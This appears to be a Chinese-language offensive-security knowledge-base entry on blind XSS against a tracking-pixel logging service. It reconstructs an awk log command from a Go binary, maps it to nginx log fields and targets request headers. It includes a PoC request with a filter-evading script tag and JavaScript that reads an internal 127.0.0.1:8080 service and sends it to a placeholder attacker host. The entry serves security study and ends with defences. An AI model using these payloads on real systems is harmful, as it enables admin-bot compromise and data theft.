---
id: web-generic-xss-log-pipeline-field-deduction-blind-xss
title: 统计像素/日志服务盲 XSS：从二进制 strings 还原 awk 日志处理命令，对照 nginx log_format 定位可注入请求头字段
type: scenario
domain: web
path: web/generic/xss
technique: log-pipeline-field-deduction-blind-xss
tags:
- xss
- blind-xss
- log
- nginx
- user-agent
- x-forwarded-for
- go-binary
- recon
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1269
  verified_at: '2026-12-14T20:08:39+08:00'
  notes: 已对照原文核对：/robots.txt 下载 Go 二进制、strings 还原 awk -F ' "' '{print $NF}' 日志处理命令、对照默认 log_format 推断字段、UA 注入 <body><sCript/sRc=http://.../1.js></scRipt> 触发盲 XSS、bot 回连暴露 127.0.0.1:8080 并给出 robots.txt 提示，均与原文及图一致；原文外带脚本未复跑。
url: /docs/web/generic/xss/web-generic-xss-log-pipeline-field-deduction-blind-xss/
draft: false
kb_aliases:
- dot server 盲 XSS
- awk 取日志末字段推断注入点
- UA 盲打管理员
- 日志处理链字段定位
---

## 一句话结论

面对只返回 1x1 像素的统计/日志服务，若后端把 nginx 访问日志交给 awk 等脚本二次处理，可从服务端二进制/脚本的 strings 中还原处理命令（如 `awk -F ' "' '{print $NF}'`），对照 nginx 默认 `log_format` 判断 `$NF` 实际落在哪个字段（UA 或 XFF），再分别对这些请求头 fuzz 并投放外带 payload，即可在管理员/bot 浏览器渲染日志的环节触发盲 XSS。

## 原理

- **统计像素服务**：`/123` 之类路径返回 1x1 GIF 并写 nginx access log，是常见的埋点/统计实现；攻击者可控的是请求头（UA、XFF、Referer 等）。
- **日志二次处理**：服务端用类似 `cat /tmp/test.txt | awk -F ' "' '{print $NF}' >> /tmp/data.txt` 的命令把每行按「空格+双引号」切分取最后一个字段，说明日志会被下游程序再次读取/展示。
- **字段定位**：nginx 默认 `log_format main` 为 `$remote_addr - $remote_user [$time_local] "$request" $status $body_bytes_sent "$http_referer" "$http_user_agent" "$http_x_forwarded_for"`；按 `-F ' "'` 切分时 `$NF` 落在最后一个引号字段（通常是 XFF，视日志格式/结尾而定），需要结合格式推断或直接对候选头逐个 fuzz。
- **盲 XSS 触发**：处理后的日志被管理员面板/bot 以 HTML 渲染且未编码，UA 中的 `<body><sCript/sRc=...></scRipt>`（大小写混合绕过简单黑名单）在 bot 浏览器执行，外带脚本回连攻击者。
- **为什么值得记录**：从二进制/脚本字符串反推日志处理链，是确定「哪个请求头会被下游渲染」的高效方法，比盲目 fuzz 全部头更快命中；盲 XSS 成功后还可借 bot 的 Referer/回连暴露内网服务入口。

## 触发条件

- 目标提供统计像素/日志采集接口，请求头可任意设置；
- 日志经脚本/程序二次处理并渲染到管理员页面或 bot 浏览器，且未做 HTML 编码；
- 攻击者可观察外带请求（有公网监听或回连通道）。

## 利用步骤

1. 从 `/robots.txt` 等位置找到服务端程序/脚本（本例为 Go 二进制），用 IDA 函数名/`strings` 确认日志路径与处理命令（如 awk 取 `$NF`）。
2. 对照 nginx 默认 `log_format` 判断 `$NF` 对应字段，列出候选请求头（XFF、UA、Referer）。
3. 分别向候选头注入带外带特征的 payload（如 `<body><sCript/sRc=http://attacker/1.js></scRipt>`），监听回连。
4. 命中后编写外带脚本，利用 bot 环境读取页面/内网服务（如 `fetch('http://127.0.0.1:8080')` 再把结果回传），并留意 bot 请求的 Referer 泄露内网地址。
5. 用外带结果确认执行上下文与可达内网目标，继续内网横向。

## PoC

```text
GET /123 HTTP/1.1
Host: <target>
User-Agent: <body><sCript/sRc=http://<attacker>/1.js></scRipt>
```

外带脚本（在 bot 中执行）：

```javascript
fetch('http://127.0.0.1:8080').then(r=>r.text()).then(d=>{fetch('http://<attacker>:9999/'+btoa(d))})
```

## 变体与关联

- 变体：字段可能是 Referer/自定义头；过滤只拦 `<script>` 时可用大小写混合/`<sCript/sRc=` 形式；无外带网络时可把结果写回站内可读位置。
- 关联：请求头入日志再后台回显的存储型 XSS [[web-generic-xss-wp-statistics-forwarded-ip-stored-admin]]、[[web-generic-xss-h3blog-username-xff-log-stored-xss]]、[[web-generic-xss-xinhu-oa-xff-login-log-stored-xss]]；XFF 入日志导致的 SQL 注入 [[web-generic-sqli-xff-sms-failure-log-insert]]；无头 bot 外带 [[web-generic-xss-headless-admin-bot-inapp-comment-echo-exfil]]。
- 边界：bot 可能限制外网访问；日志字段可能被截断/清洗；渲染位置可能在管理后台而非 bot 页面。

## 检测与防御

- 检测：审计日志展示页对请求头的输出编码；对统计像素接口的异常 UA/XFF 做规则告警。
- 防御：所有日志字段在渲染时 HTML 编码；管理面板使用 CSP 限制内联/外部脚本；不要直接渲染原始日志行。
